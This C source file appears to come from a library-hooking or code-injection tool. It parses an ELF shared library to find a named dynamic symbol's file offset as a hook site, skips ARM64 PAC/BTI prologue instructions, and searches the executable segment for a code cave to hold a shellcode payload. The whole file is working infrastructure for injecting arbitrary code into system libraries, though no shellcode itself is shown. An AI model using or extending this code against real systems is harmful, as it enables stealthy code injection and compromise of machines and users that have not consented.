/*
 * ELF parser — locates a named dynamic symbol's file offset and finds a code
 * cave in the executable PT_LOAD segment for the shellcode payload.
 *
 * SPDX-License-Identifier: GPL-2.0-only
 */
#include <string.h>
#include <errno.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>
#include <linux/elf.h>
#include <stdio.h>

/**
 * Find a code cave: first try the slack after the executable segment's last
 * byte (same page), then fall back to the largest zero run in the segment.
 */
static int findCodeCave(int elfFd, uint64_t execOffset, uint64_t execFileSize,
                        uint64_t tailOffset, size_t shellcodeSize,
                        uint64_t *outOffset) {
    long pageSize = sysconf(_SC_PAGESIZE);
    uint64_t pageRemainder = tailOffset & ((uint64_t)pageSize - 1);
    uint64_t slack = pageRemainder ? (uint64_t)pageSize - pageRemainder : 0;

    if (shellcodeSize <= slack) {
        *outOffset = tailOffset;
        return 0;
    }

    printf("shellcode (%zu) exceeds tail-page slack (%llu bytes)\n",
           shellcodeSize, (unsigned long long)slack);

    if (lseek64(elfFd, execOffset, SEEK_SET) < 0)
        return 1;

    uint64_t runStart = 0, runLength = 0, maxRunLength = 0;
    char pageBuf[4096];

    for (uint64_t bytesRead = 0; bytesRead < execFileSize; bytesRead += sizeof(pageBuf)) {
        size_t chunkSize = execFileSize - bytesRead;
        if (chunkSize > sizeof(pageBuf))
            chunkSize = sizeof(pageBuf);

        ssize_t readCount = read(elfFd, pageBuf, chunkSize);
        if (readCount <= 0)
            break;

        for (ssize_t byteIndex = 0; byteIndex < readCount; byteIndex++) {
            if (pageBuf[byteIndex] == 0) {
                if (!runLength)
                    runStart = execOffset + bytesRead + (uint64_t)byteIndex;

                if (++runLength >= shellcodeSize) {
                    *outOffset = runStart;
                    return 0;
                }
                if (runLength > maxRunLength)
                    maxRunLength = runLength;
            } else {
                runLength = 0;
            }
        }
    }

    printf("no code cave large enough (need %zu, largest %llu)\n",
           shellcodeSize, (unsigned long long)maxRunLength);
    return 1;
}

/**
 * Find the file offset of a dynamic symbol and a code cave for shellcode.
 *
 * Parameters:
 *     Mandatory:
 *         - libraryPath (const char *): Path to the ELF shared library.
 *         - symbolName (const char *): Mangled name of the target symbol.
 *         - hookOffset (uint64_t *): Receives the file offset of the symbol.
 *         - payloadOffset (uint64_t *): Receives the file offset for shellcode.
 *         - firstInstruction (uint32_t *): Receives the first instruction at hook site.
 *         - shellcodeSize (size_t): Size of the shellcode to place.
 * Returns:
 *     int: 0 on success, 1 on failure.
 */
int findHookTarget(const char *libraryPath, const char *symbolName,
                   uint64_t *hookOffset, uint64_t *payloadOffset,
                   uint32_t *firstInstruction, size_t shellcodeSize) {
    *hookOffset = 0;
    *payloadOffset = 0;

    int elfFd = open(libraryPath, O_RDONLY);
    if (elfFd < 0) {
        printf("open %s failed: %s\n", libraryPath, strerror(errno));
        return 1;
    }

    Elf64_Ehdr header;
    if (read(elfFd, (char *)&header, sizeof(header)) < (ssize_t)sizeof(header)) {
        printf("read ELF header failed: %s\n", strerror(errno));
        close(elfFd);
        return 1;
    }
    if (strncmp((char *)header.e_ident, "\x7f""ELF", 4) != 0) {
        printf("invalid ELF: %s\n", libraryPath);
        close(elfFd);
        return 1;
    }

    uint64_t execSegOffset = 0, execSegFileSize = 0, execSegVAddr = 0;

    for (int phdrIndex = 0; phdrIndex < header.e_phnum; phdrIndex++) {
        Elf64_Phdr programHeader;
        if (lseek64(elfFd, header.e_phoff + phdrIndex * sizeof(Elf64_Phdr), SEEK_SET) < 0 ||
            read(elfFd, (char *)&programHeader, sizeof(programHeader)) < 0) {
            close(elfFd);
            return 1;
        }
        if (programHeader.p_type == PT_LOAD && (programHeader.p_flags & PF_X)) {
            *payloadOffset = programHeader.p_offset + programHeader.p_filesz;
            execSegOffset = programHeader.p_offset;
            execSegFileSize = programHeader.p_filesz;
            execSegVAddr = programHeader.p_vaddr;
            break;
        }
    }

    if (execSegOffset == 0 && execSegVAddr == 0) {
        printf("no executable PT_LOAD segment in %s\n", libraryPath);
        close(elfFd);
        return 1;
    }

    /* Read section header string table. */
    if (lseek64(elfFd, header.e_shoff + header.e_shstrndx * sizeof(Elf64_Shdr), SEEK_SET) < 0) {
        close(elfFd);
        return 1;
    }
    Elf64_Shdr stringTableHeader;
    if (read(elfFd, (char *)&stringTableHeader, sizeof(stringTableHeader)) < 0) {
        close(elfFd);
        return 1;
    }

    /* Find .dynstr and .dynsym sections. */
    uint64_t dynStrOffset = 0, dynSymOffset = 0, dynSymSize = 0;

    for (int sectionIndex = 0; sectionIndex < header.e_shnum; sectionIndex++) {
        Elf64_Shdr sectionHeader;
        if (lseek64(elfFd, header.e_shoff + sectionIndex * sizeof(Elf64_Shdr), SEEK_SET) < 0 ||
            read(elfFd, (char *)&sectionHeader, sizeof(sectionHeader)) < 0) {
            close(elfFd);
            return 1;
        }

        char sectionName[32];
        if (lseek64(elfFd, sectionHeader.sh_name + stringTableHeader.sh_offset, SEEK_SET) < 0) {
            close(elfFd);
            return 1;
        }
        ssize_t nameLen = read(elfFd, sectionName, sizeof(sectionName) - 1);
        if (nameLen < 0) {
            close(elfFd);
            return 1;
        }
        sectionName[nameLen] = 0;

        if (strcmp(sectionName, ".dynstr") == 0)
            dynStrOffset = sectionHeader.sh_offset;
        if (strcmp(sectionName, ".dynsym") == 0) {
            dynSymOffset = sectionHeader.sh_offset;
            dynSymSize = sectionHeader.sh_size;
        }
    }

    if (dynStrOffset == 0 || dynSymOffset == 0) {
        printf(".dynstr or .dynsym not found in %s\n", libraryPath);
        close(elfFd);
        return 1;
    }

    /* Search for the target symbol. */
    int symbolCount = (int)(dynSymSize / sizeof(Elf64_Sym));
    for (int symIndex = 0; symIndex < symbolCount; symIndex++) {
        Elf64_Sym symbol;
        if (lseek64(elfFd, dynSymOffset + symIndex * sizeof(Elf64_Sym), SEEK_SET) < 0 ||
            read(elfFd, (char *)&symbol, sizeof(symbol)) < 0) {
            close(elfFd);
            return 1;
        }

        char symName[200];
        if (lseek64(elfFd, dynStrOffset + symbol.st_name, SEEK_SET) < 0) {
            close(elfFd);
            return 1;
        }
        ssize_t nameLen = read(elfFd, symName, sizeof(symName) - 1);
        if (nameLen < 0) {
            close(elfFd);
            return 1;
        }
        symName[nameLen] = 0;

        if (strcmp(symName, symbolName) == 0) {
            *hookOffset = symbol.st_value - execSegVAddr + execSegOffset;
            break;
        }
    }

    if (*hookOffset == 0) {
        printf("symbol %s not found in %s\n", symbolName, libraryPath);
        close(elfFd);
        return 1;
    }

    /* Read the first instruction at the hook site, skipping BTI/PAC preambles. */
    if (lseek64(elfFd, *hookOffset, SEEK_SET) < 0 ||
        read(elfFd, firstInstruction, sizeof(*firstInstruction)) < 0) {
        close(elfFd);
        return 1;
    }

    for (int advance = 0; advance < 2; advance++) {
        switch (*firstInstruction) {
        case 0xd503233f:  /* PACIASP */
        case 0xd503237f:  /* PACIBSP */
        case 0xd503241f:  /* BTI */
        case 0xd503245f:  /* BTI c */
        case 0xd503249f:  /* BTI j */
        case 0xd50324df:  /* BTI jc */
            *hookOffset += 4UL;
            if (read(elfFd, firstInstruction, sizeof(*firstInstruction)) < 0) {
                close(elfFd);
                return 1;
            }
            continue;
        default:
            break;
        }
        break;
    }

    if (findCodeCave(elfFd, execSegOffset, execSegFileSize,
                     *payloadOffset, shellcodeSize, payloadOffset)) {
        close(elfFd);
        return 1;
    }

    close(elfFd);
    return 0;
}
